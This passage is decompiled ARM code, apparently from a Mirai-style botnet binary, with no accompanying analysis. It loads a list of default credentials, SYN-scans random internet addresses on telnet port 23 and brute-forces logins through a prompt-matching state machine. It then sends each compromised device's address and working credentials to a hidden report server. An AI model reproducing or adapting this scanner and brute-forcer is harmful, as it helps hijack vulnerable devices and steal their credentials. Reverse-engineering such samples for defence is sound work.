      add_auth_entry(DAT_00015ef4,DAT_00015fc4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fc8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fcc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fd8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fdc,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fe8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015fec,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff0,1);
      add_auth_entry(DAT_00015ef4,DAT_00015f08,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff4,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ff8,1);
      add_auth_entry(DAT_00015ef4,DAT_00015ffc,1);
      add_auth_entry(DAT_00015ef4,DAT_00016000,1);
      add_auth_entry(DAT_00015ef4,DAT_00016004,1);
      do {
        iVar5 = *DAT_00015edc;
        if (local_758 != iVar5) {
          local_34 = 0;
          do {
            local_60.sa_data[10] = '\0';
            local_60.sa_data[0xb] = '\0';
            local_60.sa_data[0xc] = '\0';
            local_60.sa_data[0xd] = '\0';
            local_60.sa_family = 0;
            local_60.sa_data[0] = '\0';
            local_60.sa_data[1] = '\0';
            local_60.sa_data[2] = '\0';
            local_60.sa_data[3] = '\0';
            local_60.sa_data[4] = '\0';
            local_60.sa_data[5] = '\0';
            local_60.sa_data[6] = '\0';
            local_60.sa_data[7] = '\0';
            local_60.sa_data[8] = '\0';
            local_60.sa_data[9] = '\0';
            uVar3 = rand_next();
            pbVar1 = DAT_00015ee8;
            iVar19 = *DAT_00015ed8;
            *(undefined2 *)(DAT_00015ee8 + 4) = uVar3;
            *(int *)(pbVar1 + 0xc) = iVar19;
            do {
              do {
                do {
                  do {
                    uVar9 = rand_next();
                    pbVar1 = DAT_00015ee8;
                    uVar15 = uVar9 & 0xff;
                    uVar25 = uVar9 >> 8 & 0xff;
                  } while (uVar15 == 0 || uVar15 == 0x7f);
                } while (uVar15 == 3);
                bVar27 = 0x37 < uVar15;
                if (uVar15 != 0x38) {
                  bVar27 = uVar15 != 0xf;
                }
              } while ((((!bVar27 || (uVar15 == 0x38 || uVar15 == 0x10)) || (uVar15 == 10)) ||
                       (uVar15 == 0xc0 && uVar25 == 0xa8)) ||
                      (((((0xf < uVar25 && uVar15 == 0xac && (uVar25 < 0x20)) ||
                         ((0x3f < uVar25 && uVar15 == 100 && (uVar25 < 0x7f)))) ||
                        (uVar15 == 0xa9 && uVar25 == 0xff)) ||
                       (((0x11 < uVar25 && uVar15 == 0xc6 && (uVar25 < 0x14)) || (0xdf < uVar15)))))
                      );
              bVar27 = 10 < uVar15;
              if (uVar15 != 0xb) {
                bVar27 = uVar15 != 6;
              }
            } while ((((!bVar27 || (uVar15 == 0xb || uVar15 == 7)) ||
                      (uVar15 == 0x16 || uVar15 == 0x15)) || (uVar15 == 0x1c || uVar15 == 0x1a)) ||
                    (((uVar15 == 0x1e || uVar15 == 0x1d || (uVar15 == 0x37 || uVar15 == 0x21)) ||
                     (uVar15 == 0xd7 || uVar15 == 0xd6))));
            *(uint *)(DAT_00015ee8 + 0x10) =
                 uVar15 | (uVar25 << 0x10) >> 8 | (uVar9 >> 0x10 & 0xff) << 0x10 |
                 uVar9 & 0xff000000;
            pbVar1[10] = 0;
            pbVar1[0xb] = 0;
            uVar3 = checksum_generic(pbVar1,0x14);
            pbVar2 = DAT_00015ee8;
            pbVar1 = DAT_00015ee8 + 0x10;
            *(undefined2 *)(DAT_00015ee8 + 10) = uVar3;
            iVar19 = DAT_00015eec;
            *(undefined4 *)(DAT_00015eec + 4) = *(undefined4 *)pbVar1;
            *(undefined2 *)(iVar19 + 2) = 0x1700;
            *(undefined2 *)(iVar19 + 0x10) = 0;
            uVar3 = checksum_tcpudp(pbVar2,pbVar2 + 0x14,0x1400,0x14);
            pbVar1 = DAT_00015ee8;
            iVar19 = *DAT_00015ee4;
            local_60.sa_data._2_4_ = *(undefined4 *)(DAT_00015ee8 + 0x10);
            *(undefined2 *)(DAT_00015eec + 0x10) = uVar3;
            local_60.sa_data._0_2_ = *(undefined2 *)(DAT_00015eec + 2);
            local_60.sa_family = 2;
            sendto(iVar19,pbVar1,0x28,0x4000,&local_60,0x10);
            local_34 = local_34 + 1;
            local_758 = iVar5;
          } while (local_34 < 0x180);
        }
        piVar10 = __GI___errno_location();
        iVar5 = 0;
        while( true ) {
          do {
            *piVar10 = 0;
            uVar9 = recvfrom(*DAT_00015ee4,auStack_74a,0x5ea,0x4000,(sockaddr *)0x0,(socklen_t *)0x0
                            );
            if (((int)uVar9 < 1) || (*piVar10 == 0xb)) goto LAB_0001595c;
          } while (((((uVar9 < 0x28) ||
                     ((((local_73a != *DAT_00015ed8 || (local_741 != '\x06')) ||
                       (local_736 != 0x1700)) ||
                      (((uint)local_734 != (uVar8 & 0xffff) || ((local_729 & 2) == 0)))))) ||
                    ((local_729 & 0x10) == 0)) || (((local_729 & 4) != 0 || ((local_729 & 1) != 0)))
                   ) || (uVar9 = (local_72e >> 0x18 | (local_72e & 0xff0000) >> 8 |
                                  (local_72e & 0xff00) << 8 | local_72e << 0x18) - 1,
                        (uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                        uVar9 * 0x1000000) != local_73e));
          if (0x7f < iVar5) break;
          iVar19 = iVar5 * 0x120 + *DAT_00015ee0;
          if (*(int *)(iVar19 + 0xc) != 0) {
            iVar26 = *DAT_00015ee0 + (iVar5 + 1) * 0x120;
            do {
              iVar19 = iVar26;
              iVar5 = iVar5 + 1;
              if (iVar5 == 0x80) goto LAB_0001595c;
              iVar26 = iVar19 + 0x120;
            } while (*(int *)(iVar19 + 0xc) != 0);
          }
          if (iVar19 == 0) break;
          *(uint *)(iVar19 + 0x10) = local_73e;
          *(undefined2 *)(iVar19 + 0x14) = 0x1700;
          setup_connection();
        }
LAB_0001595c:
        local_e0.fds_bits[0] = 0;
        iVar5 = 4;
        do {
          iVar19 = iVar5 + 4;
          *(undefined4 *)((int)local_e0.fds_bits + iVar5) = 0;
          iVar5 = iVar19;
        } while (iVar19 != 0x80);
        local_160.fds_bits[0] = 0;
        iVar5 = 4;
        do {
          iVar19 = iVar5 + 4;
          *(undefined4 *)((int)local_160.fds_bits + iVar5) = 0;
          iVar5 = iVar19;
        } while (iVar19 != 0x80);
        uVar15 = 0;
        uVar9 = 0;
        local_34 = 0;
        do {
          iVar5 = local_34 * 0x120 + *DAT_00015ee0;
          uVar25 = *(uint *)(iVar5 + 0xc);
          if (uVar25 < 2) {
            uVar16 = 5;
          }
          else {
            uVar16 = 0x1e;
          }
          if (uVar25 != 0) {
            if (uVar16 < (uint)(*DAT_00015edc - *(int *)(iVar5 + 8))) {
              close(*(int *)(iVar5 + 4));
              uVar16 = *(uint *)(iVar5 + 0xc);
              uVar25 = uVar16;
              if (uVar16 < 3) {
                uVar25 = 0;
              }
              *(undefined4 *)(iVar5 + 4) = 0xffffffff;
              if (uVar16 < 3) {
                *(uint *)(iVar5 + 0xc) = uVar25;
                *(char *)(iVar5 + 0x11c) = (char)uVar25;
              }
              else {
                cVar17 = *(char *)(iVar5 + 0x11c) + '\x01';
                *(char *)(iVar5 + 0x11c) = cVar17;
                if (cVar17 == '\x1e') {
                  *(undefined4 *)(iVar5 + 0xc) = 0;
                  *(undefined1 *)(iVar5 + 0x11c) = 0;
                }
                else {
                  setup_connection(iVar5);
                }
              }
            }
            else if (uVar25 == 1) {
              uVar25 = *(uint *)(iVar5 + 4);
              if ((int)uVar9 < (int)uVar25) {
                uVar9 = uVar25;
              }
              local_160.fds_bits[uVar25 >> 5] =
                   local_160.fds_bits[uVar25 >> 5] | 1 << (uVar25 & 0x1f);
            }
            else {
              uVar25 = *(uint *)(iVar5 + 4);
              local_e0.fds_bits[uVar25 >> 5] = local_e0.fds_bits[uVar25 >> 5] | 1 << (uVar25 & 0x1f)
              ;
              if ((int)uVar15 < (int)uVar25) {
                uVar15 = uVar25;
              }
            }
          }
          local_34 = local_34 + 1;
        } while (local_34 < 0x80);
        local_44.tv_sec = 1;
        if ((int)uVar9 < (int)uVar15) {
          uVar9 = uVar15;
        }
        local_44.tv_usec = 0;
        select(uVar9 + 1,&local_e0,&local_160,(fd_set *)0x0,&local_44);
        tVar6 = time((time_t *)0x0);
        local_34 = 0;
        *DAT_00015edc = tVar6;
        do {
          piVar22 = (int *)(local_34 * 0x120 + *DAT_00015ee0);
          uVar9 = piVar22[1];
          if (uVar9 != 0xffffffff) {
            iVar5 = (uVar9 >> 5) * 4;
            uVar15 = uVar9 & 0x1f;
            if ((local_160.fds_bits[uVar9 >> 5] >> uVar15 & 1U) != 0) {
              local_3c = 4;
              local_38 = 0;
              iVar5 = getsockopt(uVar9,1,4,&local_38,&local_3c);
              if (iVar5 != 0 || local_38 != 0) {
                close(piVar22[1]);
                piVar22[3] = 0;
                piVar22[1] = -1;
                *(undefined1 *)(piVar22 + 0x47) = 0;
                goto LAB_00015c74;
              }
              piVar22[3] = 2;
              uVar14 = rand_next();
              __aeabi_uidivmod(uVar14,*DAT_00016014);
              if (0 < *DAT_00016018) {
                iVar19 = *DAT_0001601c;
                iVar5 = 0;
                do {
                  if (((uint)*(ushort *)(iVar19 + 8) <= (extraout_r1 & 0xffff)) &&
                     ((extraout_r1 & 0xffff) < (uint)*(ushort *)(iVar19 + 10))) goto LAB_00016924;
                  iVar5 = iVar5 + 1;
                  iVar19 = iVar19 + 0x10;
                } while (iVar5 != *DAT_00016018);
              }
              iVar19 = 0;
LAB_00016924:
              uVar15 = piVar22[1] & 0x1f;
              iVar5 = ((uint)piVar22[1] >> 5) << 2;
              *piVar22 = iVar19;
              piVar22[6] = 0;
            }
            if ((*(int *)((int)local_e0.fds_bits + iVar5) >> uVar15 & 1U) != 0) {
LAB_00015b5c:
              iVar5 = piVar22[3];
switchD_00015bec_default:
              if (iVar5 != 0) {
                if (piVar22[6] == 0x100) {
                  memmove(piVar22 + 7,piVar22 + 0x17,0xc0);
                  piVar22[6] = piVar22[6] + -0x40;
                }
                piVar24 = piVar22 + 7;
                *piVar10 = 0;
                pcVar20 = (char *)((int)piVar24 + piVar22[6]);
                sVar11 = recv(piVar22[1],pcVar20,0x100 - piVar22[6],0x4000);
                if (0 < sVar11) {
                  iVar5 = 0;
                  do {
                    if (pcVar20[iVar5] == '\0') {
                      pcVar20[iVar5] = 'A';
                    }
                    iVar5 = iVar5 + 1;
                  } while (iVar5 != sVar11);
LAB_00015bc8:
                  tVar6 = *DAT_00015edc;
                  piVar22[6] = piVar22[6] + sVar11;
                  piVar22[2] = tVar6;
                  do {
                    iVar5 = piVar22[3];
                    switch(iVar5) {
                    case 2:
                      iVar5 = piVar22[6];
                      piVar21 = piVar24;
                      for (iVar19 = 0; iVar19 < iVar5; iVar19 = iVar19 + 2) {
                        while( true ) {
                          if ((char)*piVar21 != -1) goto LAB_0001661c;
                          pcVar20 = (char *)((int)piVar21 + 1);
                          if ((char *)((int)piVar24 + iVar5) <= pcVar20) goto LAB_0001661c;
                          if (*(char *)((int)piVar21 + 1) == -1) break;
                          if (*(char *)((int)piVar21 + 1) == -3) {
                            __buf = aiStack_4d;
                            memcpy(auStack_2d,DAT_00016008,3);
                            memcpy(__buf,DAT_0001600c,9);
                            if ((char *)((int)piVar24 + piVar22[6]) <= (char *)((int)piVar21 + 2))
                            goto LAB_0001661c;
                            if (*(char *)((int)piVar21 + 2) != '\x1f') {
                              if ((char)*piVar21 == -3) {
                                *(char *)piVar21 = -4;
                              }
                              else if ((char)*piVar21 == -5) {
                                *(char *)piVar21 = -3;
                              }
                              goto LAB_000165b4;
                            }
                            send(piVar22[1],auStack_2d,3,0x4000);
                            iVar5 = piVar22[1];
                            __n = 9;
                          }
                          else {
                            if ((char *)((int)piVar24 + iVar5) <= (char *)((int)piVar21 + 2))
                            goto LAB_0001661c;
LAB_000165b4:
                            if (*pcVar20 == -3) {
                              *pcVar20 = -4;
                            }
                            else if (*pcVar20 == -5) {
                              *pcVar20 = -3;
                            }
                            if (*(char *)((int)piVar21 + 2) == -3) {
                              *(char *)((int)piVar21 + 2) = -4;
                            }
                            else if (*(char *)((int)piVar21 + 2) == -5) {
                              *(char *)((int)piVar21 + 2) = -3;
                            }
                            iVar5 = piVar22[1];
                            __n = 3;
                            __buf = piVar21;
                          }
                          send(iVar5,__buf,__n,0x4000);
                          iVar5 = piVar22[6];
                          iVar19 = iVar19 + 3;
                          piVar21 = (int *)((int)piVar21 + 3);
                          if (iVar5 <= iVar19) goto LAB_0001661c;
                        }
                        piVar21 = (int *)((int)piVar21 + 2);
                      }
LAB_0001661c:
                      if (0 < iVar19) {
                        piVar22[3] = 3;
                      }
                      goto LAB_00016550;
                    case 3:
                      iVar5 = piVar22[6];
                      iVar19 = iVar5 + -1;
                      if (iVar19 < 1) {
LAB_000163ec:
                        table_unlock_val(0x26);
                        table_unlock_val(0x27);
                        uVar14 = table_retrieve_val(0x26,&local_3c);
                        uVar12 = table_retrieve_val(0x27,&local_3c);
                        iVar19 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                        iVar19 = iVar19 + 1;
                        if (iVar19 != 0) {
                          iVar19 = 1;
                        }
                        if (iVar19 == 0) {
                          iVar19 = util_memsearch(piVar24,piVar22[6],uVar12,local_3c - 1);
                          iVar19 = iVar19 + 1;
                          if (iVar19 != 0) {
                            iVar19 = 1;
                          }
                          if (iVar19 == 0) {
                            table_lock_val(0x26);
                            table_lock_val(0x27);
                            iVar5 = piVar22[3];
                            goto switchD_00015bec_default;
                          }
                        }
                        table_lock_val(0x26);
                        table_lock_val(0x27);
                        if (iVar19 < 1) goto LAB_00016550;
                      }
                      else {
                        cVar17 = *(char *)((int)piVar22 + iVar5 + 0x1b);
                        if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                           ((cVar17 != '#' && (cVar17 != '%')))) {
                          iVar5 = (int)piVar22 + iVar5 + 0x1c;
                          do {
                            iVar19 = iVar19 + -1;
                            if (iVar19 == 0) goto LAB_000163ec;
                            cVar17 = *(char *)(iVar5 + -2);
                          } while ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                   (cVar17 != '#')) && (iVar5 = iVar5 + -1, cVar17 != '%'));
                        }
                        iVar19 = iVar19 + 1;
                        table_lock_val(0x26);
                        table_lock_val(0x27);
                      }
                      send(piVar22[1],*(void **)*piVar22,(uint)*(byte *)((undefined4 *)*piVar22 + 3)
                           ,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      piVar22[3] = 4;
                      goto LAB_00016550;
                    case 4:
                      iVar5 = piVar22[6];
                      iVar19 = iVar5 + -1;
                      if (iVar19 < 1) {
LAB_000164d4:
                        table_unlock_val(0x25);
                        uVar14 = table_retrieve_val(0x25,&local_3c);
                        iVar19 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                        iVar19 = iVar19 + 1;
                        if (iVar19 != 0) {
                          iVar19 = 1;
                        }
                        if (iVar19 == 0) {
                          table_lock_val(0x25);
                          iVar5 = piVar22[3];
                          goto switchD_00015bec_default;
                        }
                        table_lock_val(0x25);
                      }
                      else {
                        cVar17 = *(char *)((int)piVar22 + iVar5 + 0x1b);
                        if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) && (cVar17 != '#')
                           ) {
                          iVar5 = (int)piVar22 + iVar5 + 0x1c;
                          do {
                            iVar19 = iVar19 + -1;
                            if (iVar19 == 0) goto LAB_000164d4;
                            cVar17 = *(char *)(iVar5 + -2);
                          } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                  (iVar5 = iVar5 + -1, cVar17 != '#'));
                        }
                        iVar19 = iVar19 + 1;
                        table_lock_val(0x25);
                      }
                      send(piVar22[1],*(void **)(*piVar22 + 4),(uint)*(byte *)(*piVar22 + 0xd),
                           0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      piVar22[3] = 5;
LAB_00016550:
                      if (iVar19 == 0) goto LAB_00015b5c;
                      break;
                    case 5:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x1e);
                      pvVar7 = (void *)table_retrieve_val(0x1e,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x1e);
                      piVar22[3] = 6;
                      break;
                    case 6:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                 (cVar17 != '#')) && (iVar26 = iVar26 + -1, cVar17 != '%'));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x21);
                      pvVar7 = (void *)table_retrieve_val(0x21,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x21);
                      piVar22[3] = 7;
                      break;
                    case 7:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) && (cVar17 != '#'))
                         && (cVar17 != '%')) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x1f);
                      pvVar7 = (void *)table_retrieve_val(0x1f,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x1f);
                      piVar22[3] = 8;
                      break;
                    case 8:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x1d);
                      pvVar7 = (void *)table_retrieve_val(0x1d,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x1d);
                      piVar22[3] = 9;
                      break;
                    case 9:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                 (cVar17 != '#')) && (iVar26 = iVar26 + -1, cVar17 != '%'));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x20);
                      pvVar7 = (void *)table_retrieve_val(0x20,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x20);
                      piVar22[3] = 10;
                      break;
                    case 10:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) && (cVar17 != '#'))
                         && (cVar17 != '%')) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x22);
                      pvVar7 = (void *)table_retrieve_val(0x22,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x22);
                      piVar22[3] = 0xb;
                      break;
                    case 0xb:
                      table_unlock_val(0x24);
                      uVar14 = table_retrieve_val(0x24,&local_3c);
                      iVar5 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                      if (iVar5 == -1) {
                        table_lock_val(0x24);
                        table_unlock_val(0x23);
                        uVar14 = table_retrieve_val(0x23,&local_3c);
                        iVar19 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                        table_lock_val(0x23);
                        if (iVar19 != -1) {
                          if (0 < iVar19) {
                            local_2a[0] = (undefined2)piVar22[5];
                            local_3c = piVar22[4];
                            puVar23 = (undefined4 *)*piVar22;
                            _Var4 = fork();
                            if (_Var4 < 1 && _Var4 != -1) {
                              iVar5 = socket(2,1,0);
                              if (iVar5 == -1) {
LAB_00016a70:
                                exit(0);
                              }
                              table_unlock_val(0x29);
                              table_retrieve_val(0x29,0);
                              puVar13 = (undefined1 *)resolv_lookup();
                              if (puVar13 != (undefined1 *)0x0) {
                                local_60.sa_family = 2;
                                iVar19 = *(int *)(puVar13 + 4);
                                uVar14 = rand_next();
                                __aeabi_uidivmod(uVar14,*puVar13);
                                local_60.sa_data._2_4_ =
                                     *(undefined4 *)(iVar19 + extraout_r1_00 * 4);
                                local_60.sa_data._0_2_ = 0xd15f;
                                resolv_entries_free(puVar13);
                                table_lock_val(0x29);
                                iVar19 = connect(iVar5,&local_60,0x10);
                                if (iVar19 == -1) {
                                  close(iVar5);
                                  exit(0);
                                }
                                local_38 = local_38 & 0xffffff00;
                                send(iVar5,&local_38,1,0x4000);
                                send(iVar5,&local_3c,4,0x4000);
                                send(iVar5,local_2a,2,0x4000);
                                send(iVar5,puVar23 + 3,1,0x4000);
                                send(iVar5,(void *)*puVar23,(uint)*(byte *)(puVar23 + 3),0x4000);
                                send(iVar5,(void *)((int)puVar23 + 0xd),1,0x4000);
                                send(iVar5,(void *)puVar23[1],(uint)*(byte *)((int)puVar23 + 0xd),
                                     0x4000);
                                close(iVar5);
                                goto LAB_00016a70;
                              }
                            }
                            close(piVar22[1]);
                            piVar22[1] = -1;
                            piVar22[3] = 0;
                          }
                          goto LAB_00016550;
                        }
                        goto LAB_00015b5c;
                      }
                      table_lock_val(0x24);
                      close(piVar22[1]);
                      cVar17 = (char)piVar22[0x47] + '\x01';
                      piVar22[1] = -1;
                      *(char *)(piVar22 + 0x47) = cVar17;
                      if (cVar17 == '\x1e') {
                        piVar22[3] = 0;
                        *(undefined1 *)(piVar22 + 0x47) = 0;
                      }
                      else {
                        setup_connection(piVar22);
                      }
                      iVar19 = -1;
                      break;
                    default:
                      goto switchD_00015bec_default;
                    }
                    iVar5 = piVar22[6];
                    if (iVar5 <= iVar19) {
                      iVar19 = iVar5;
                    }
                    piVar22[6] = iVar5 - iVar19;
                    memmove(piVar24,(char *)((int)piVar24 + iVar19));
                  } while( true );
                }
                if (sVar11 == 0) {
                  *piVar10 = 0x68;
                }
                else {
                  if (sVar11 != -1) goto LAB_00015bc8;
                  if (*piVar10 == 0xb) goto LAB_00015c74;
                }
                uVar15 = close(piVar22[1]);
                bVar18 = (char)piVar22[0x47] + 1;
                uVar25 = (uint)bVar18;
                *(byte *)(piVar22 + 0x47) = bVar18;
                uVar9 = uVar25;
                if (0x1d < uVar25) {
                  uVar15 = 0;
                  uVar9 = uVar15;
                }
                piVar22[1] = -1;
                if (uVar25 < 0x1e) {
                  setup_connection(piVar22);
                }
                else {
                  piVar22[3] = uVar15;
                  *(char *)(piVar22 + 0x47) = (char)uVar9;
                }
              }
            }
          }
LAB_00015c74:
          local_34 = local_34 + 1;
        } while (local_34 < 0x80);
      } while( true );
    }
    close(*DAT_00015ee4);
  }
  exit(0);
}

// ---- kill @ 000182f8 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  undefined4 extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__pid) {
    iVar1 = __aeabi_read_tp(__pid,__sig,-__pid,*(undefined4 *)(DAT_0001832c + 0x1831c));
    *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
    __pid = -1;
  }
  return __pid;
}

// ---- sscanf @ 0001a730 ----

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  undefined4 in_r2;
  undefined4 in_r3;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  uStack_8 = in_r2;
  uStack_4 = in_r3;
  iVar1 = vsscanf(__s,__format,&uStack_8);
  return iVar1;
}

// ---- vsscanf @ 0001a760 ----

int vsscanf(char *__s,char *__format,__gnuc_va_list __arg)

{
  size_t sVar1;
  int iVar2;
  int *piVar3;
  undefined2 local_60;
  undefined1 local_5e;
  char *local_5c;
  char *local_58;
  char *local_54;
  char *local_50;
  char *local_4c;
  char *local_48;
  char *local_44;
  char *local_40;
  char *local_34;
  _IO_FILE *local_2c;
  int local_28;
  _IO_lock_t *p_Stack_24;
  int iStack_20;
  int local_1c;
  _IO_lock_t *p_Stack_18;
  int iStack_14;
  
  piVar3 = (int *)(DAT_0001a800 + 0x1a774 + DAT_0001a804);
  local_28 = *piVar3;
  p_Stack_24 = (_IO_lock_t *)piVar3[1];
  iStack_20 = piVar3[2];
  local_5c = (char *)0xfffffffe;
  local_2c = (_IO_FILE *)0x1;
  local_60 = 0xa1;
  local_40 = (char *)0x0;
  local_5e = 0;
  local_34 = (char *)0x0;
  local_58 = __s;
  local_50 = __s;
  local_1c = local_28;
  p_Stack_18 = p_Stack_24;
  iStack_14 = iStack_20;
  sVar1 = strlen(__s);
  local_54 = __s + sVar1;
  local_4c = local_54;
  local_48 = local_54;
  local_44 = __s;
  iVar2 = vfscanf((FILE *)&local_60,__format,__arg);
  return iVar2;
}

// ---- __sys_connect @ 0001baac ----

uint __sys_connect(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001baec);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bad8)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- connect @ 0001baf0 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001bb5c + 0x1bb04 + DAT_0001bb60) == 0) {
    iVar1 = __sys_connect();
    return iVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  iVar1 = __sys_connect(__fd,__addr,__len);
  __libc_disable_asynccancel(uVar2);
  return iVar1;
}

// ---- __sys_recvfrom @ 0001bce4 ----

uint __sys_recvfrom(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001bd28);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bd18)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- recvfrom @ 0001bd2c ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
